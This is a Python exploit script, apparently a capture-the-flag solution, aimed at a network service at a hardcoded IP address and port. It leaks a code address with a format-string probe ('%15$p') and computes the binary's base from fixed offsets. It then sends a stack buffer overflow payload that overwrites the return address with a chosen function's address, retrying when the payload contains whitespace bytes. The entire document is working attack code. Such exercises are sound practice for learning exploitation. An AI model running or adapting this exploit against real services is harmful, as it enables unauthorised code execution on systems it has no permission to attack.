import re, socket, struct
HOST, PORT = '34.100.195.217', 5000
WS = set(b' \t\n\r\x0b\x0c')
for attempt in range(1, 30):
    s = socket.create_connection((HOST, PORT), timeout=5)
    s.settimeout(5)
    buf = b''
    while b'Enter input: ' not in buf:
        buf += s.recv(4096)
    s.sendall(b'%15$p\n')
    buf = b''
    while b'Enter input again: ' not in buf:
        buf += s.recv(4096)
    leak = int(re.search(rb'0x[0-9a-fA-F]+', buf).group(0), 16)
    base = leak - 0x120c
    p = base + 0x1169
    payload = b'A'*64 + b'B'*8 + struct.pack('<Q', p)
    if any(b in WS for b in payload[0x40:]):
        s.close()
        print('whitespace retry', hex(base))
        continue
    s.sendall(payload + b'\n')
    out = b''
    while True:
        try:
            c = s.recv(4096)
        except socket.timeout:
            break
        if not c:
            break
        out += c
    s.close()
    print('DIRECT', hex(p), repr(out))
    break
